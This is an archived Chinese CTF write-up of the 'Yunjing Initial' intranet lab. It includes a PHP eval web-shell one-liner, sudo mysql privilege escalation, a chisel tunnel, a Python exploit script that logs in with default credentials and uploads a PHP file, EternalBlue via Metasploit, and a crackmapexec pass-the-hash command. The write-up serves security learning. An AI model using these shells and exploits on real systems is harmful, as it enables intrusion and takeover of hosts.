---
title: 云镜-Initial
author: D05TL3
blog_name: D05TL3's blog
blog_url: https://ml-hacker.github.io/
source_url: https://ml-hacker.github.io/posts/initial
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- delete blog
- 安全
- 博客
summary: CTF 比赛题目的解题思路与复现记录。
license: 版权归原作者所有
content_hash: sha256:24d3b9aabef15aeb9e86877f48846d643ef973be0ac2aa3585042d9d44e5d83c
---

> **原文标题**：云镜-Initial
> **作者 / 博客**：D05TL3（[D05TL3's blog](https://ml-hacker.github.io/)）
> **原文链接**：<https://ml-hacker.github.io/posts/initial>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

进来是一个登陆页面

![](./images/01.webp)

![](./images/02.png)

注册不了账号指向了#，所以我们看看哪里能打
fscan扫一下发现think5.0.23然后打rce

![](./images/03.webp)

然后尝试写一句话木马
`echo '<?php eval($_POST[cmd]); ?>' > shell.php`

![](./images/04.webp)

yj连一下
然后sudo -l看一下有什么能用的
这里再拓展一下sudo语法

```shell
sudo [options] [command]
```

- `-b`：在后台执行指令；
- `-E`：继承当前环境变量；
- `-h`：显示帮助；
- `-H`：将 HOME 环境变量设为新身份的 HOME 环境变量；
- `-k`：结束密码的有效期限，也就是下次再执行 `sudo` 时便需要输入密码；
- `-l`：列出目前用户可执行与无法执行的指令；
- `-p`：改变询问密码的提示符号；
- `-s<shell>`：执行指定的 shell；
- `-u<user>`：以指定的用户作为新的身份。若不加上此参数，则预设以 root 作为新的身份；
- `-v`：延长密码有效期限 5 分钟；
- `-V`：显示版本信息。

![](./images/05.webp)

发现有一个mysql，然后利用mysql提权
这里的逻辑就是，看一下我们能用的哪一个命令有sudo权限，然后利用这个权限去打高权限

![](./images/06.webp)

关于`mysql -e`这个命令的解释

![](./images/07.webp)

所以我们先读文件，找一下flag在哪里

![](./images/08.webp)

![](./images/09.webp)

拿下第一段
`flag{60b53231-`
然后接着打内网,传一个fscan上去

![](./images/10.webp)

记得给执行权限

![](./images/11.webp)

然后在内网的资源，所以我们需要建立一个内网隧道，这里用chisel
安装:

![](./images/12.webp)

第一次用这个工具所以也要了解一下原理吧:

![](https://camo.githubusercontent.com/d250e1da1498830bc77ba11dcff241c1cc4ac4fcba9882df3259579ba9b439f7/68747470733a2f2f646f63732e676f6f676c652e636f6d2f64726177696e67732f642f317035335657787a474e667938726a722d6d5738707669734a6d686b6f4c6c383276416763744f5f366631772f7075623f773d39363026683d373230)

建立了一个隧道并且利用ssh加密传输保证了安全性
vps上reverse代理

![](./images/13.webp)

然后靶机上给一个正向

![](./images/14.webp)

最后配置一下火狐即可访问

![](./images/15.webp)

![](./images/16.webp)

然后这里先配一下kali的proxychains因为后续要用到

![](./images/17.webp)

然后利用poc打后台（省略了前面弱口令部分，其实就一个base64加密爆破即可）
exp.python

```tag
import requests

session = requests.session()

url_pre = 'http://172.22.1.18/'
url1 = url_pre + '?a=check&m=login&d=&ajaxbool=true&rnd=533953'
url2 = url_pre + '/index.php?a=upfile&m=upload&d=public&maxsize=100&ajaxbool=true&rnd=798913'
url3 = url_pre + '/task.php?m=qcloudCos|runt&a=run&fileid=11'

data1 = {
    'rempass': '0',
    'jmpass': 'false',
    'device': '1625884034525',
    'ltype': '0',
    'adminuser': 'YWRtaW4=',
    'adminpass': 'YWRtaW4xMjM=',
    'yanzm': ''
}

r = session.post(url1, data=data1)
r = session.post(url2, files={'file': open('1.php', 'r+')})

filepath = str(r.json()['filepath'])
filepath = "/" + filepath.split('.uptemp')[0] + '.php'
id = r.json()['id']
print(id)
print(filepath)
url3 = url_pre + f'/task.php?m=qcloudCos|runt&a=run&fileid={id}'

r = session.get(url3)
r = session.get(url_pre + filepath + "?1=system('dir');")
print(r.text)
```

![](./images/18.webp)

成功写入

![](./images/19.webp)

蚁剑连接一下（注意配一下代理）

![](./images/20.webp)

![](./images/21.webp)

flag02:`2ce3-4813-87d4-`

然后还有一台机器

![](./images/22.webp)

这里fscan之前扫到过时ms17-101打的
这里跟着猫and狗师傅用msf吧（当一会脚本小子！）

```tag
proxychains4 msfconsole use exploit/windows/smb/ms17_010_eternalblue
set payload windows/x64/meterpreter/bind_tcp_uuid
set RHOSTS 172.22.1.21
exploit
```

![](./images/23.webp)

拿下

![](./images/24.webp)

拿到hash后直接打就行

```shell
proxychains crackmapexec smb 172.22.1.2 -u administrator -H10cf89a850fb1cdbe6bb432b859164c8 -d xiaorang.lab -x "type Users\Administrator\flag\flag03.txt"
```

参考链接:
<https://fushuling.com/index.php/2023/08/27/%E6%98%A5%E7%A7%8B%E4%BA%91%E5%A2%83%C2%B7initial/>
